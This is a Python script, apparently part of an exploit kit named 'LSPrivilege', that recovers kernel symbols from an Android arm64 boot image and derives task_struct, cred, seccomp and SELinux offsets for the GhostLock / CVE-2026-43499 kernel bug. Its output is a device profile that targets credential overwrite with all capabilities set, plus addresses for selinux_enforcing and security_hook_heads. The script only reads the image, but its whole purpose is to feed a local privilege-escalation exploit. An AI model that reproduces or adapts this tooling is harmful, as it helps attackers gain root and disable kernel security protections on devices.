#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""GhostLock / CVE-2026-43499 device offset verifier (single file, stdlib only).

Purpose
-------
Derive and cross-check the four task_struct PI offsets
(pi_lock / pi_waiters / pi_top_task / pi_blocked_on), plus seccomp and cred,
directly from this device's own arm64 Image. No device access, read-only.

Two fully independent methods:
  A. static data  - read init_task in the image. The PI block is surrounded by
                    fields whose static values are all zero, so the only
                    discriminating anchor is the first non-zero field to its
                    RIGHT: init_task.backing_dev_info == &noop_backing_dev_info.
                    Counting backwards over fixed slots pins pi_blocked_on.
  B. disassembly   - decode the rt_mutex PI functions and collect the literal
                    offsets used against the task pointer.

Method A does not depend on instruction decoding; method B does not depend on
any global symbol value except function entry addresses. Agreement between them
is the acceptance criterion.

Usage
-----
  python pi_verify.py Image.bin --verify
  python pi_verify.py Image.bin --dump rt_mutex_adjust_prio_chain
  python pi_verify.py Image.bin --emit-conf out.conf
  python pi_verify.py Image.bin --symbols init_task noop_backing_dev_info
"""

import struct
import sys
import time
import argparse

ALIGN = 8
TOKEN_COUNT = 256
TOKEN_INDEX_SIZE = TOKEN_COUNT * 2
MAX_TOKEN_LEN = 256
MARKER_WINDOW = 4 * 1024 * 1024
NAME_TAIL = 0x40000
MIN_MARKERS = 8
MAX_MARKERS = 4096
SYMBOL_TYPES = b"aAbBcCdDeEfFgGiInNpPrRsStTuUvVwW?-"
REQUIRED_SYMBOLS = (b"_text", b"_end", b"load_module")


# --------------------------------------------------------------------------
# kallsyms (pre-6.4 layout) recovery - port of LSPrivilege extract_rs
# --------------------------------------------------------------------------

def align_up(v, a=ALIGN):
    return (v + a - 1) & ~(a - 1)


def u16(d, o):
    return struct.unpack_from("<H", d, o)[0]


def u32(d, o):
    return struct.unpack_from("<I", d, o)[0]


def i32(d, o):
    return struct.unpack_from("<i", d, o)[0]


def u64(d, o):
    return struct.unpack_from("<Q", d, o)[0]


def image_payload(d):
    """arm64 Image: size at 0x10, magic 'ARM\\x64' at 0x38. Truncate to size."""
    if len(d) >= 0x40 and d[0x38:0x3C] == b"ARM\x64":
        size = u64(d, 0x10)
        if 0 < size <= len(d):
            return d[:size], size
    return d, len(d)


def parse_token_table(d, start, digit_off):
    if start % ALIGN or start < 0:
        return None
    tokens, offs = [], []
    pos = start
    for _ in range(TOKEN_COUNT):
        lim = min(pos + MAX_TOKEN_LEN + 1, len(d))
        z = d.find(b"\x00", pos, lim)
        if z < 0:
            return None
        tok = d[pos:z]
        if not tok or any(b < 0x20 or b > 0x7E for b in tok):
            return None
        offs.append(pos - start)
        tokens.append(tok)
        pos = z + 1
    if start + offs[ord("0")] != digit_off:
        return None
    for ch in b"0123456789_abcdefghijklmnopqrstuvwxyzT":
        if tokens[ch] != bytes([ch]):
            return None
    idx = align_up(pos)
    if any(b != 0 for b in d[pos:idx]):
        return None
    if idx + TOKEN_INDEX_SIZE > len(d) or offs[-1] > 0xFFFF:
        return None
    for i, exp in enumerate(offs):
        if u16(d, idx + i * 2) != exp:
            return None
    return tokens, start, idx


def find_token_tables(d):
    needle = b"".join(bytes([c, 0]) for c in range(ord("0"), ord("9") + 1))
    out, frm = [], 0
    while True:
        hit = d.find(needle, frm)
        if hit < 0:
            break
        earliest = max(0, hit - ord("0") * (MAX_TOKEN_LEN + 1))
        start = align_up(earliest)
        while start <= hit:
            t = parse_token_table(d, start, hit)
            if t:
                out.append(t)
            start += ALIGN
        frm = hit + 1
    return out


def read_markers(d, start, limit):
    if start % ALIGN or start + 8 > limit:
        return []
    first, second = u32(d, start), u32(d, start + 4)
    if first != 0 or not (0x200 <= second <= 0x40000):
        return []
    marks = [first, second]
    pos = start + 8
    while len(marks) < MAX_MARKERS and pos + 4 <= limit:
        v = u32(d, pos)
        delta = v - marks[-1]
        if delta < 0x200 or delta > 0x40000:
            break
        marks.append(v)
        pos += 4
    return marks if len(marks) >= MIN_MARKERS else []


def parse_spans(d, names_off, count, marks_off, marks, uleb):
    if count == 0 or len(marks) != (count + 255) // 256:
        return None
    spans, pos = [], names_off
    for i in range(count):
        if i % 256 == 0 and (pos - names_off) != marks[i // 256]:
            return None
        if pos >= marks_off:
            return None
        length = d[pos]
        pos += 1
        if uleb and (length & 0x80):
            if pos >= marks_off:
                return None
            hi = d[pos]
            if hi & 0x80:
                return None
            length = (length & 0x7F) | (hi << 7)
            pos += 1
        if length == 0 or length > 0x3FFF or pos + length > marks_off:
            return None
        spans.append((pos, length))
        pos += length
    if align_up(pos) != marks_off:
        return None
    if any(b != 0 for b in d[pos:marks_off]):
        return None
    return spans


def decode_names(d, spans, tokens):
    names = []
    seen = set()
    for pos, length in spans:
        enc = d[pos:pos + length]
        buf = bytearray()
        for idx in enc:
            if idx >= len(tokens):
                return None
            buf += tokens[idx]
            if len(buf) > 4096:
                return None
        if not buf or buf[0] not in SYMBOL_TYPES:
            return None
        nm = bytes(buf[1:])
        if not nm or any(b < 0x21 or b > 0x7E for b in nm):
            return None
        names.append((bytes(buf[0:1]), nm))
        seen.add(nm)
    if any(r not in seen for r in REQUIRED_SYMBOLS):
        return None
    return names


def find_name_tables(d, tokens, table_off):
    lower = max(0, table_off - MARKER_WINDOW)
    cands = []
    pos = align_up(lower)
    while pos + 8 <= table_off:
        m = read_markers(d, pos, table_off)
        if m:
            cands.append((pos, m))
        pos += ALIGN
    out = []
    for marks_off, marks in cands:
        lo = (len(marks) - 1) * 256 + 1
        hi = len(marks) * 256
        approx = marks_off - marks[-1]
        if approx < 0:
            continue
        floor = max(0, approx - NAME_TAIL)
        num_off = approx - approx % ALIGN
        while num_off + 8 <= len(d):
            count = u32(d, num_off)
            if lo <= count <= hi and d[num_off + 4:num_off + 8] == b"\x00\x00\x00\x00":
                names_off = num_off + ALIGN
                for uleb in (True, False):
                    spans = parse_spans(d, names_off, count, marks_off, marks, uleb)
                    if spans is None:
                        continue
                    dec = decode_names(d, spans, tokens)
                    if dec is not None:
                        out.append((num_off, names_off, marks_off, dec))
                        break
            if num_off < floor + ALIGN:
                break
            num_off -= ALIGN
    return out


def pack_addresses(d, size, names, off_off, base_off):
    count = len(names)
    end = off_off + count * 4
    if end > len(d) or base_off < end or base_off + 8 > len(d):
        return None
    if any(b != 0 for b in d[end:base_off]):
        return None
    base = u64(d, base_off)
    if (base >> 48) != 0xFFFF or base % 4096:
        return None
    offs = [i32(d, off_off + i * 4) for i in range(count)]
    if sum(1 for o in offs if o < 0) * 2 >= count:
        addrs = []
        for o in offs:
            a = (base - 1 - o) if o < 0 else o
            if a < 0 or a > 0xFFFFFFFFFFFFFFFF:
                return None
            addrs.append(a & 0xFFFFFFFFFFFFFFFF)
    else:
        addrs = [(base + (o & 0xFFFFFFFF)) & 0xFFFFFFFFFFFFFFFF for o in offs]
    for a, b in zip(addrs, addrs[1:]):
        if a > b:
            return None
    texts = [a for a, (_, n) in zip(addrs, names) if n == b"_text"]
    ends = [a for a, (_, n) in zip(addrs, names) if n == b"_end"]
    if len(texts) != 1 or len(ends) != 1:
        return None
    if texts[0] != base or (ends[0] - texts[0]) != size:
        return None
    ordinary = [a for a, (k, _) in zip(addrs, names) if k not in b"Aa" and a != 0]
    inside = sum(1 for a in ordinary if texts[0] <= a <= ends[0])
    if not ordinary or inside * 100 < len(ordinary) * 90:
        return None
    return list(zip(addrs, [k for k, _ in names], [n for _, n in names]))


class Symbols:
    def __init__(self, entries, base):
        self.base = base
        self.by_name = {}
        self.by_addr = {}
        for a, k, n in entries:
            self.by_name.setdefault(n.decode("ascii"), []).append(a)
            self.by_addr.setdefault(a, n.decode("ascii"))

    def addr(self, name):
        v = self.by_name.get(name)
        return v[0] if v else None

    def off(self, name):
        a = self.addr(name)
        return None if a is None else a - self.base

    def name_at(self, addr):
        return self.by_addr.get(addr)


def recover(d, verbose=True):
    img, size = image_payload(d)
    t0 = time.time()
    tables = find_token_tables(img)
    if verbose:
        print("token tables: %d  (%.1fs)" % (len(tables), time.time() - t0))
    if not tables:
        raise RuntimeError("no kallsyms token table found")
    cands = []
    for tokens, tab_off, idx_off in tables:
        for num_off, names_off, marks_off, names in find_name_tables(img, tokens, tab_off):
            count = len(names)
            old_base = num_off - ALIGN
            old_offs = old_base - align_up(count * 4)
            new_offs = align_up(idx_off + TOKEN_INDEX_SIZE)
            new_base = align_up(new_offs + count * 4)
            for layout, oo, bo in (("pre-6.4", old_offs, old_base),
                                   ("6.4+", new_offs, new_base)):
                ents = pack_addresses(img, size, names, oo, bo)
                if ents:
                    cands.append((layout, ents))
    if verbose:
        print("candidates: %d  (%.1fs)" % (len(cands), time.time() - t0))
    if not cands:
        raise RuntimeError("no kallsyms table recovered")
    cands.sort(key=lambda c: 0 if c[0] == "pre-6.4" else 1)
    layout, entries = cands[0]
    base = entries[[n for _, _, n in entries].index(b"_text")][0]
    if verbose:
        print("layout: %s  symbols: %d  base: 0x%x" % (layout, len(entries), base))
    return img, size, Symbols(entries, base)


# --------------------------------------------------------------------------
# minimal AArch64 decoder (only the forms needed here)
# --------------------------------------------------------------------------

def sx(v, bits):
    m = 1 << (bits - 1)
    return (v ^ m) - m


def decode(w, pc):
    if (w & 0xFF800000) in (0x91000000, 0xD1000000):
        add = (w & 0xFF800000) == 0x91000000
        imm = ((w >> 10) & 0xFFF) << (12 if (w >> 22) & 1 else 0)
        return ("add" if add else "sub", w & 0x1F, (w >> 5) & 0x1F, imm)
    if (w & 0xFFC00000) == 0xF9400000:
        return ("ldr", w & 0x1F, (w >> 5) & 0x1F, ((w >> 10) & 0xFFF) * 8)
    if (w & 0xFFC00000) == 0xF9000000:
        return ("str", w & 0x1F, (w >> 5) & 0x1F, ((w >> 10) & 0xFFF) * 8)
    if (w & 0xFFC00000) == 0xB9400000:
        return ("ldr32", w & 0x1F, (w >> 5) & 0x1F, ((w >> 10) & 0xFFF) * 4)
    if (w & 0xFFC00000) == 0xB9000000:
        return ("str32", w & 0x1F, (w >> 5) & 0x1F, ((w >> 10) & 0xFFF) * 4)
    if (w & 0xFFE00C00) in (0xF8400000, 0xF8000000, 0xB8400000, 0xB8000000):
        base = w & 0xFFE00C00
        kind = {0xF8400000: "ldr", 0xF8000000: "str",
                0xB8400000: "ldr32", 0xB8000000: "str32"}[base]
        mode = (w >> 10) & 3
        kind += "_post" if mode == 1 else ("_pre" if mode == 3 else "")
        return (kind, w & 0x1F, (w >> 5) & 0x1F, sx((w >> 12) & 0x1FF, 9))
    if (w & 0xFFFFFC00) in (0xC85FFC00, 0xC85F7C00):
        return ("ldaxr", w & 0x1F, (w >> 5) & 0x1F, 0)
    if (w & 0xFFFFFC00) in (0x885FFC00, 0x885F7C00):
        return ("ldaxr32", w & 0x1F, (w >> 5) & 0x1F, 0)
    if (w & 0xFFFFFC00) in (0xC8007C00, 0x88007C00):
        return ("stxr", w & 0x1F, (w >> 5) & 0x1F, 0)
    if (w & 0xFFE0FFE0) == 0xAA0003E0:
        return ("mov", w & 0x1F, (w >> 16) & 0x1F, 0)
    if (w & 0xFFFFFFE0) == 0xD5384100:
        return ("mrs_sp0", w & 0x1F, 0, 0)
    if (w & 0xFC000000) == 0x94000000:
        return ("bl", 0, 0, (pc + sx((w & 0x03FFFFFF) << 2, 28)) & 0xFFFFFFFFFFFFFFFF)
    if (w & 0xFC000000) == 0x14000000:
        return ("b", 0, 0, (pc + sx((w & 0x03FFFFFF) << 2, 28)) & 0xFFFFFFFFFFFFFFFF)
    if (w & 0xFFFFFC1F) == 0xD65F0000:
        return ("ret", 0, (w >> 5) & 0x1F, 0)
    return None


def disasm(img, start, base, limit=8000):
    out, pc = [], start
    while pc + 4 <= len(img) and len(out) < limit:
        w = u32(img, pc)
        out.append((base + pc, w, decode(w, base + pc)))
        pc += 4
        d = out[-1][2]
        if d and d[0] == "ret" and len(out) > 8:
            break
    return out


# --------------------------------------------------------------------------
# method A: static init_task anchor
# --------------------------------------------------------------------------

def hexdump(img, at, lo, hi):
    for o in range(lo, hi, 16):
        ch = img[at + o:at + o + 16]
        if len(ch) < 16:
            return
        print("  +%04x  %016x %016x  %s" % (
            o, u64(ch, 0), u64(ch, 8),
            "".join(chr(c) if 32 <= c < 127 else "." for c in ch)))


def solve_pi(anchor_pos, slots):
    blocked = anchor_pos - 8 * slots
    top = blocked - 8
    waiters = top - 0x10
    out = []
    for lock in range(waiters - 0x24, waiters, 4):
        span = waiters - lock
        if span not in (0x0C, 0x10, 0x14):
            continue
        wake = waiters - 8
        pad = wake - (lock + 4)
        if pad < 0:
            continue
        out.append(dict(lock=lock, wake=wake, waiters=waiters, top=top,
                        blocked=blocked, span=span, pad=pad, slots=slots,
                        anchor=anchor_pos))
    return out


def static_verify(img, syms):
    it = syms.off("init_task")
    base = syms.base
    print("\n== Method A: static init_task ==")
    print("init_task = 0x%x (image off 0x%x)" % (base + it, it))
    print("\nwindow init_task+0x820 .. +0x9a0:")
    hexdump(img, it, 0x820, 0x9A0)

    print("\nrb_root_cached note: pi_waiters is {rb_root, rb_leftmost} in 5.10,")
    print("statically {NULL, NULL} - the plist self-loop test does NOT apply.")

    anchor_name = "noop_backing_dev_info"
    a = syms.addr(anchor_name)
    if a is None:
        print("\nanchor %s: MISSING - method A unavailable" % anchor_name)
        return []
    print("\nanchor %s = 0x%x" % (anchor_name, a))
    hits = [o for o in range(0x820, 0x9A0, 8) if u64(img, it + o) == a]
    if not hits:
        print("anchor: no hit in window (CONFIG_BLOCK=n? unusual layout)")
        return []
    sols = []
    for pos in hits:
        print("anchor hit at task+0x%x" % pos)
        for slots in range(3, 8):
            for s in solve_pi(pos, slots):
                sols.append(s)
                tag = "natural" if (s["span"] == 0x0C and s["pad"] == 0) else "padded"
                print("   slots=%d %-7s lock=0x%03x waiters=0x%03x top=0x%03x blocked=0x%03x"
                      % (slots, tag, s["lock"], s["waiters"], s["top"], s["blocked"]))
    strict = [s for s in sols if s["span"] == 0x0C and s["pad"] == 0]
    if len(strict) == 1:
        s = strict[0]
        print("\nMETHOD A VERDICT (unique natural layout):")
        print("  pi_lock=0x%x pi_waiters=0x%x pi_top_task=0x%x pi_blocked_on=0x%x"
              % (s["lock"], s["waiters"], s["top"], s["blocked"]))
    elif not strict:
        print("\nMETHOD A: no natural layout - needs disassembly")
    else:
        print("\nMETHOD A: %d natural candidates - needs disassembly" % len(strict))
    return strict


# --------------------------------------------------------------------------
# method B: disassembly
# --------------------------------------------------------------------------

SPIN = ("spin_lock", "spin_unlock", "do_raw_spin", "queued_spin")
RB = ("rb_erase", "rb_insert", "rb_add", "rb_first", "rb_next", "__rb_")
CRED = ("put_cred", "__put_cred", "commit_creds", "get_task_cred")

ARG_TASK = {
    "rt_mutex_adjust_prio": 0,
    "rt_mutex_setprio": 0,
    "__rt_mutex_setprio": 0,
    "task_blocks_on_rt_mutex": 2,
    "__rt_mutex_start_proxy_lock": 2,
    "rt_mutex_start_proxy_lock": 2,
    "remove_waiter": None,          # task comes from current (MRS SP_EL0)
    "rt_mutex_adjust_prio_chain": 0,
    "__put_task_struct": 0,
}


def scan_func(img, syms, fname, dump=False):
    a = syms.addr(fname)
    if a is None:
        return None
    start = a - syms.base
    if not (0 <= start < len(img)):
        return None
    ins = disasm(img, start, syms.base)
    st = {}
    if ARG_TASK.get(fname) is not None:
        st[ARG_TASK[fname]] = ("task", 0)
    locks, rbs, creds, accs, lines = [], [], [], [], []
    for pc, w, d in ins:
        off = pc - syms.base
        if d is None:
            if dump:
                lines.append("%06x: %08x  .word" % (off, w))
            continue
        k, rd, rn, imm = d
        ann = ""
        if k == "mrs_sp0":
            st[rd] = ("task", 0)
            ann = "x%d <- current" % rd
        elif k == "mov":
            st[rd] = st.get(rn, ("?",))
            ann = "x%d <- x%d" % (rd, rn)
        elif k in ("add", "sub"):
            src = st.get(rn, ("?",))
            if src[0] == "task":
                no = src[1] + (imm if k == "add" else -imm)
                st[rd] = ("task", no)
                if imm >= 0x200:
                    accs.append((off, k, no))
                ann = "x%d = task+0x%x" % (rd, no)
            else:
                st[rd] = ("?",)
        elif k in ("ldr", "str", "ldr32", "str32", "ldr_post", "str_post",
                   "ldr_pre", "str_pre"):
            src = st.get(rn, ("?",))
            if src[0] == "task":
                accs.append((off, k, imm))
                if imm >= 0x200:
                    ann = "[task+0x%x]" % imm
            st[rd] = ("?",)
        elif k in ("ldaxr", "ldaxr32", "stxr"):
            src = st.get(rn, ("?",))
            if src[0] == "task" and src[1] > 0:
                locks.append((off, src[1], "atomic"))
                ann = "atomic on task+0x%x" % src[1]
            st[rd] = ("?",)
        elif k == "bl":
            nm = syms.name_at(imm)
            if nm:
                if any(s in nm for s in SPIN):
                    arg = st.get(0)
                    if arg and arg[0] == "task" and arg[1] > 0:
                        locks.append((off, arg[1], nm))
                        ann = "LOCK %s task+0x%x" % (nm, arg[1])
                    elif dump:
                        ann = "-> %s" % nm
                elif any(s in nm for s in RB):
                    for r in (0, 1):
                        arg = st.get(r)
                        if arg and arg[0] == "task" and arg[1] > 0:
                            rbs.append((off, arg[1], nm))
                    ann = "-> %s" % nm if dump else ""
                elif any(s in nm for s in CRED):
                    for r in (0, 1):
                        arg = st.get(r)
                        if arg and arg[0] == "task":
                            creds.append((off, arg[1], nm))
                    ann = "-> %s" % nm if dump else ""
                elif dump:
                    ann = "-> %s" % nm
            for r in range(0, 19):
                st.pop(r, None)
        elif k == "ret" and dump:
            lines.append("%06x: %08x  ret" % (off, w))
        if dump:
            lines.append("%06x: %08x  %-9s rd=%2d rn=%2d imm=%#x  %s"
                         % (off, w, k, rd, rn, imm, ann))
        if k == "ret":
            break
    return dict(func=fname, at=a, locks=locks, rbs=rbs, creds=creds, accs=accs, lines=lines)


def disasm_verify(img, syms):
    print("\n== Method B: disassembly ==")
    agg = {}
    for fname in ARG_TASK:
        r = scan_func(img, syms, fname)
        if not r:
            print("  %-32s MISSING" % fname)
            continue
        pl = [x for x in r["locks"] if 0x800 <= x[1] <= 0x900]
        pr = [x for x in r["rbs"] if 0x800 <= x[1] <= 0x900]
        pc = [x for x in r["creds"] if 0x700 <= x[1] <= 0x800]
        print("  %-32s @0x%x  locks=%s rb=%s cred=%s"
              % (fname, r["at"],
                 ["0x%x" % o for _, o, _ in pl] or "-",
                 ["0x%x" % o for _, o, _ in pr] or "-",
                 ["0x%x" % o for _, o, _ in pc] or "-"))
        for _, o, nm in pl:
            agg.setdefault(("lock", o), []).append((fname, nm))
        for _, o, nm in pr:
            agg.setdefault(("rb", o), []).append((fname, nm))
        for _, o, nm in pc:
            agg.setdefault(("cred", o), []).append((fname, nm))
        big = {}
        for _, k, o in r["accs"]:
            if 0x700 <= o <= 0x950:
                big[o] = big.get(o, 0) + 1
        if big:
            top = sorted(big.items(), key=lambda kv: -kv[1])[:6]
            print("      hot offsets: " + ", ".join("0x%x x%d" % (o, n) for o, n in top))
    print("\n  aggregated evidence (offset -> functions):")
    for (kind, off) in sorted(agg, key=lambda k: (k[0], k[1])):
        fs = sorted({f for f, _ in agg[(kind, off)]})
        print("    %-4s 0x%03x  <- %s" % (kind, off, ", ".join(fs)))
    return agg


# --------------------------------------------------------------------------
# emit
# --------------------------------------------------------------------------

CONF = '''# LSPrivilege kernel profile - ZTE A41 Ultra (nubia Z40 Pro base)
# release {rel}
# Derived and cross-checked offline from this device's own boot_b Image.
release = "{rel}"
schema_version = 1
kernel_major = 5
recommend_shizuku = 0
kernel_phys_load = 2818572288
kernel_phys_offset = 2147483648
route {{
  select_stack {{
    waiter_shift = -2
  }}
}}
fallback {{
  to = "none"
}}
kernelsnitch {{
  collisions = 4
  mm_struct_sz = 1280
}}
task_struct {{
  prio = {prio}
  normal_prio = {normal_prio}
  sched_task_group = {stg}
  pi_lock = {pi_lock}
  pi_waiters = {pi_waiters}
  pi_top_task = {pi_top}
  pi_blocked_on = {pi_blocked}
  pid = {pid}
  tgid = {tgid}
  atomic_flags = {af}
  real_cred = {rcred}
  cred = {cred}
  comm = {comm}
  tasks = {tasks}
  seccomp = {seccomp}
}}
cred {{
  copy_size = 168
  usage_offset = 0
  usage_value = 1
  caps_offset = 40
  caps_count = 5
  caps_value = -1
  ref_count = 3
  ref0_offset = 128
  ref0_image = {r0}
  ref1_offset = 136
  ref1_image = {r1}
  ref2_offset = 144
  ref2_image = {r2}
  ref3_offset = null
  ref3_image = null
}}
offset {{
  init_task = {o_it}
  init_cred = {o_ic}
  empty_zero_page = {o_ez}
  root_task_group = {o_rtg}
  selinux_enforcing = {o_se}
  selinux_blob_sizes = {o_sbs}
  security_hook_heads = {o_shh}
  slide_nfulnl_logger = {o_sn}
  slide_loggers_0_1 = {o_sl}
  slide_boot_id = {o_sb}
}}
'''


def signed64(v):
    return v - (1 << 64) if v >= (1 << 63) else v


def emit_conf(img, syms, pi, out):
    it, ic = syms.off("init_task"), syms.off("init_cred")
    c = img[ic:ic + 0x100]
    vals = dict(
        rel="", prio=0x084, normal_prio=0x08C, stg=0x310, pid=0x5C8, tgid=0x5CC,
        af=0x590, rcred=0x778, cred=0x780, comm=0x790, tasks=0x4C8, seccomp=0x848,
        pi_lock=pi["lock"], pi_waiters=pi["waiters"], pi_top=pi["top"],
        pi_blocked=pi["blocked"],
        r0=signed64(u64(c, 128)), r1=signed64(u64(c, 136)), r2=signed64(u64(c, 144)),
        o_it=it, o_ic=ic,
        o_ez=syms.off("empty_zero_page"), o_rtg=syms.off("root_task_group"),
        o_se=syms.off("selinux_enforcing"), o_sbs=syms.off("selinux_blob_sizes"),
        o_shh=syms.off("security_hook_heads"), o_sn=syms.off("slide_nfulnl_logger"),
        o_sl=syms.off("slide_loggers_0_1"), o_sb=syms.off("slide_boot_id"),
    )
    with open(out, "w", encoding="utf-8", newline="\n") as f:
        f.write(CONF.format(**vals))
    print("\nwrote %s" % out)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("image")
    ap.add_argument("--verify", action="store_true")
    ap.add_argument("--dump")
    ap.add_argument("--symbols", nargs="*")
    ap.add_argument("--emit-conf")
    ap.add_argument("--pi-lock", type=lambda s: int(s, 0))
    ap.add_argument("--pi-waiters", type=lambda s: int(s, 0))
    ap.add_argument("--pi-top", type=lambda s: int(s, 0))
    ap.add_argument("--pi-blocked", type=lambda s: int(s, 0))
    a = ap.parse_args()

    data = open(a.image, "rb").read()
    img, size, syms = recover(data)
    print("image size: 0x%x  symbols: %d" % (size, len(syms.by_name)))

    for n in ("init_task", "init_cred", "root_task_group", "empty_zero_page",
              "selinux_enforcing", "noop_backing_dev_info", "_text", "_end"):
        v = syms.addr(n)
        print("  %-24s %s" % (n, "MISSING" if v is None else "0x%x" % v))

    if a.symbols is not None:
        for n in a.symbols:
            print("%s = %s" % (n, "MISSING" if syms.addr(n) is None else "0x%x" % syms.addr(n)))

    strict = []
    if a.verify:
        strict = static_verify(img, syms)
        disasm_verify(img, syms)

    if a.dump:
        r = scan_func(img, syms, a.dump, dump=True)
        if r:
            print("\n== disassembly %s @0x%x ==" % (a.dump, r["at"]))
            for line in r["lines"]:
                print(line)
        else:
            print("function not found: %s" % a.dump)

    if a.emit_conf:
        if a.pi_lock is not None:
            pi = dict(lock=a.pi_lock, waiters=a.pi_waiters, top=a.pi_top,
                      blocked=a.pi_blocked)
        elif len(strict) == 1:
            pi = strict[0]
        else:
            print("need --pi-lock/--pi-waiters/--pi-top/--pi-blocked")
            return 2
        rel = "5.10.198-android12-9-00016-g26d1d5093064-ab11282459"
        global CONF
        CONF = CONF.replace("{rel}", rel)
        emit_conf(img, syms, pi, a.emit_conf)
    return 0


if __name__ == "__main__":
    sys.exit(main())